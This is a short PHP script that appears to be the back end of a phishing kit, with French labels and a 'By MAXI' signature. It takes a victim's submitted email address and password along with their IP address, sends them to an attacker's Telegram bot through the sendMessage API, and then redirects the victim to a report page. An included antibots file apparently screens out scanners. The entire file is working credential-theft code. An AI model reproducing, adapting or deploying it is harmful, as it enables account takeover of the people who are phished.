<?php

include "antibots.php";
include "token.php";

$ip = getenv("REMOTE_ADDR");
$InfoDATE   = date("d-m-Y h:i:sa");




if(isset($_POST['sub'])){
	$message .= '
	
Adresse Email   =  '.$_POST['mail'].'
Mot de passe   =  '.$_POST['pass'].'

------------ '.$ip.' ------------
-------------------By MAXI  ------------------
';
file_get_contents("https://api.telegram.org/bot$tokn/sendMessage?chat_id=$id&text=" . urlencode($message)."" );




    header("Refresh: 0; URL=../rapport2.html");
    exit();
}


?>